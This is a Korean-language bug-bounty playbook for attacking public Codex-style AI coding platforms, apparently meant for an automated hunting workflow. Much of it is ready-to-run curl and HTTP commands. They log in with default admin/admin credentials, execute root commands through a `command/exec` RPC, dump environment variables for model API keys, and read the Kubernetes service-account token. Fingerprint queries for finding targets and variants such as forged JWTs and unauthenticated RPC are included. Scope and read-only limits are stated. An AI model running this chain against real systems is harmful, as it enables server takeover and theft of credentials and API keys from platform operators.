# 클라우드 IDE / Codex 계열 AI 코딩 플랫폼: 약한 비밀번호 → Root RCE → 자격 증명 체인

> 유형: 인증 결함 + 위험 RPC + 컨테이너/클러스터 자격 증명 체인  
> 보고서 작성 여부는 `vuln-report-format.md`만 따른다. 단축표 포인터는 제목으로 검색한다.

---

## Codex 계열 코딩 플랫폼 RPC (단축표 포인터 있음)

식별: 공용 웹 코딩 플랫폼에 `/tenant-api/login` + `/codex-api/rpc`(또는 유사한 테넌트 로그인 + Codex RPC)가 있다. 대화 엔드포인트 bash 도구가 아니며(해당 점검은 `agent-tool-exec-test.md` 참고), VS Code 무로그인 environ 열람도 아니다(해당 점검은 `path-traversal-lfi-test.md` 참고).

공격: 현재 사이트만 대상으로 한다. 기본 비밀번호로 세션을 확보한 뒤 `command/exec` / `fs/*` / `env`를 호출한다. Cookie 없이 `meta/methods`도 시도한다. 식별하더라도 현재 사이트만 점검하며 새 시드로 shodan 검색하는 것은 금지한다.

성공 기준: root 권한이며 hostname이 영속 컴퓨팅 평면 Pod 형태이고, 클러스터 SA 또는 모델 Key를 읽을 수 있는 경우.

오탐: 와일드카드 인증서 임시 인스턴스가 수시로 파기되는 경우, 로그인만 가능하고 RPC가 없는 경우, 모델이 말로만 실행했다고 답하는 경우. 절반의 체인(로그인만 성공)은 RPC를 계속 찾되, 단축표에는 완전 침투로 기록하지 않는다.

---

## 1. 패턴 프로필 (발견 시 테스트)

| 특징 | 예시 |
|------|------|
| 도메인/제품 | AI 코딩 어시스턴트, playbook, Codex 계열 콘솔 (특정 업체에 한정하지 않음) |
| 경로 | `/tenant-api/login`, `/codex-api/rpc`, `/tenant-api/*` |
| 프레임워크 흔적 | OpenAI Codex, `@openai/codex`, thread/model RPC |
| 환경 | dev / pre / fat / gray / sandbox (**공용 웹에 노출된 DEV를 우선 스캔**한 뒤 운영 환경 동형 대상을 찾는다) |
| 기본 계정/비밀번호 | 이 형태 콘솔의 기본 자격 증명 (`admin/admin` 계열). 사이트마다 로그인 폼 사전을 돌리는 것이 **아니다** |

**한 줄 체인:**

```
약한 비밀번호/비인가 로그인 → 테넌트 세션(JWT/Cookie)
  → POST /codex-api/rpc method=command/exec (root)
  → env / fs로 클러스터 SA + 모델 API Key + 초대 코드 열람
  → 할당량 소진 / 잠재적 측면 이동 / 지속성 확보
```

---

## 2. 최소 탐지 매트릭스 (각 후보 Host)

### 2.1 핑거프린트

```bash
# 로그인 면
curl -sk -o /dev/null -w "%{http_code}" -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" -d '{"username":"x","password":"y"}'

# RPC 면 (Cookie 없이도 오류 형태 확인: 401 vs method not found vs 직통)
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -d '{"method":"meta/methods","params":{}}'
```

생존 신호:
- 로그인이 전체 사이트 405 HTML이 아니라 JSON(userId / session / 비밀번호 오류)을 반환함
- RPC가 JSON-RPC 형태 / methods 목록 / 미로그인 명시 오류를 반환함
- 프런트엔드 제목에 codex / playbook / 코딩 플랫폼 문구가 포함됨

### 2.2 약한 비밀번호 (로그인)

**현재 사이트**의 이 형태 콘솔에 대한 기본 자격 증명만 시도한다 (`dig-scope` §4.1.1: 로그인 폼 사전 대입은 필수 항목이 아님). 한눈에 확인:

```bash
curl -sk -X POST "https://HOST/tenant-api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin"}' -D -
```

흔한 조합: `admin/admin`, `admin/123456`. `TENANT_ADMIN_USERNAMES` / 초대 코드가 있으면 키로 활용한다. 진입점이 없거나 거짓으로 판정되면 중단하며 CAPTCHA에 매달리지 않는다.

성공: `Set-Cookie: tenant_session=...` 또는 body에 `userId` + admin 권한이 포함됨.

### 2.3 RCE / 파일 / 메타 메서드 (로그인 후)

```bash
# 메서드 열거
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"meta/methods","params":{}}'

# 명령 실행 (최소 증명: id / whoami / hostname)
curl -sk -X POST "https://HOST/codex-api/rpc" \
  -H "Content-Type: application/json" \
  -b "tenant_session=SESSION" \
  -d '{"method":"command/exec","params":{"command":["id"]}}'

# 디렉터리 / 파일 읽기
-d '{"method":"fs/readDirectory","params":{"path":"/"}}'
-d '{"method":"fs/readFile","params":{"path":"/etc/os-release"}}'

# 환경 변수 (키)
-d '{"method":"command/exec","params":{"command":["env"]}}'

# 클러스터 SA (컨테이너가 클러스터 내부인 경우)
-d '{"method":"command/exec","params":{"command":["cat","/var/run/secrets/kubernetes.io/serviceaccount/token"]}}'
```

**위험 메서드 목록 (적중 시 고가치):**

| method | 의미 |
|--------|------|
| `command/exec` | 임의 명령 실행 |
| `fs/readFile` / `fs/writeFile` / `fs/remove` / `fs/readDirectory` | 파일 시스템 |
| `meta/methods` | 기능 면 열거 |
| `thread/start` / `model/list` | AI 세션 및 모델 (Key 소진) |
| git 관련 RPC | 코드 저장소 읽기/쓰기 |

---

## 3. 피해 증명 작성 기준 (SRC)

우선 증거 순서:

1. **Root RCE**: `id` → `uid=0(root)` (최소, 재검증 가능)
2. **환경 및 영속 서비스**: hostname이 무작위 임시 샌드박스 문구가 아닌 컴퓨팅 평면 Pod 명칭임
3. **키**: 모델 `*_API_KEY` (보고서에서는 중간 구간 마스킹 가능)
4. **클러스터**: `KUBERNETES_SERVICE_HOST` + SA token 열람 가능
5. **초대 코드 / 관리자 사용자명**: 영속 계정 가입 가능
6. **RPC 면 범위**: 80+ methods 중 위험 목록 일부를 발췌하면 충분함

**경계 명시:**
- 공용 웹 비인가 여부 / 단순 약한 비밀번호 여부
- root 여부, 클러스터 내부 여부
- Key를 외부 모델 할당량 소진에 사용할 수 있는지 여부
- DEV vs 운영: DEV만 있다면 본문에 환경을 명시한다. **prod 동형**을 함께 찾으면 더 확실하다

**오탐 재확인:** 와일드카드 인증서 임시 인스턴스가 수시로 파기되는 경우 → 완전 침투로 인정하지 않는다. 영속 컴퓨팅 평면 + 자격 증명 체인까지 확보돼야 작성한다. 절반(로그인만 있고 RPC 없음)은 계속 탐색하되 완료 표에 넣지 않는다.

---

## 4. 자산 탐색

**현재 사이트만 점검한다.** `/tenant-api/login`, `/codex-api/rpc`를 식별하면 본 host에서 §2를 실행한다. 식별했다는 이유로 새 시드를 열어 shodan에서 전 세계의 유사 스킨을 검색하는 것은 금지한다(hunt-iter 시작 원칙; `dig-scope` 단일 시드 완결). 우수 루트 도메인은 피드백만 하고 현재 시드의 남은 활성 면을 다 판 뒤 검색한다.

아래 쿼리는 **현재 작업의 현재 시드가 이미 Codex / 코딩 플랫폼 유형일 때만** 현재 시드 결과를 확인하는 용도로 사용한다. 같은 프레임워크를 발견했다고 별도 작업을 여는 용도가 아니다:

```
body="/codex-api/rpc" || body="/tenant-api/login"
body="codex-api" && body="tenant"
body="@openai/codex" || body="command/exec"
```

현재 사이트 JS 내의 `tenant-api`, `codex-api`, RPC method, 초대 코드는 현재 사이트 목록에만 기록하고 새 시드를 여는 데 쓰지 않는다.

---

## 5. 동형 변형 (admin/admin에만 머물지 말 것)

1. **무인증 RPC**: Cookie 없이 직접 `command/exec` / `meta/methods` 호출
2. **가입 인터페이스 + 고정 초대 코드**: env 또는 프런트엔드 하드코딩 `TENANT_INVITE_CODE`
3. **JWT 약한 키 / 알고리즘 none**: `tenant_session`으로 admin 위조
4. **WebSocket / 다른 게이트웨이**: 동일 출처 Codex가 WS로 명령 전달
5. **동일 시드 sibling**: `-dev`를 제거한 운영 host에서 가벼운 차분만 확인한다(새 path / 응답 코드 변화가 있을 때만 승격). 이를 위해 새 시드 shodan 검색은 금지한다
6. **멀티 테넌트 격리**: 일반 사용자 session에서도 `command/exec`가 가능한지 확인 (수직 권한 상승 RCE)

---

## 6. 운영 규율

- 명령 실행은 **id / hostname / 지정 경로 읽기 전용 cat**만 수행한다. 파괴적 쓰기, 채굴, 내부망 무차별 대입은 금지한다
- 키를 보고서에 쓸 때는 마스킹 정책을 따른다(플랫폼이 원문을 요구하면 그대로 첨부하고, 그렇지 않으면 중간 마스킹 + 길이 명시)
- 업로드/다운로드 가능 수준에서 멈추지 않는다. 본 체인의 가치는 **RCE + 키 + 클러스터**다
- 절반의 체인(로그인만 성공, RCE 없음)은 RPC를 계속 탐색한다

---

## 7. 대조 골격 (실제 사이트 없음)

| 항목 | 값 |
|------|-----|
| 로그인 | `POST /tenant-api/login` 기본 비밀번호 → `tenant_session` |
| RCE | `POST /codex-api/rpc` `command/exec` → root |
| 환경 | 컴퓨팅 평면 Pod, 클러스터 API 내부망 |
| 체인 자산 | 모델 Key, SA token, 초대 코드, 광범위 RPC |
| 작성 여부 | `vuln-report-format.md`만 따른다. DEV 인정 여부는 SRC 기준 확인, prod 동형이 있으면 더 확실함 |

재현 골격 (HOST / SESSION은 현재 사이트의 실제 값으로 교체):

```http
POST /tenant-api/login HTTP/1.1
Host: HOST
Content-Type: application/json

{"username":"admin","password":"admin"}
```

```http
POST /codex-api/rpc HTTP/1.1
Host: HOST
Content-Type: application/json
Cookie: tenant_session=SESSION

{"method":"command/exec","params":{"command":["id"]}}
```

---

## 8. 한 줄 요약

**공용 웹 Codex 계열 코딩 플랫폼: 현재 사이트에서 먼저 `/tenant-api/login` 기본 비밀번호와 가입 코드를 확인한 뒤, `/codex-api/rpc`의 `command/exec`+`fs/*`+`env`를 점검하여 root+클러스터+API Key로 체인을 완결한다. 식별하더라도 현재 사이트만 점검하며 영속 운영 환경을 우선한다.**
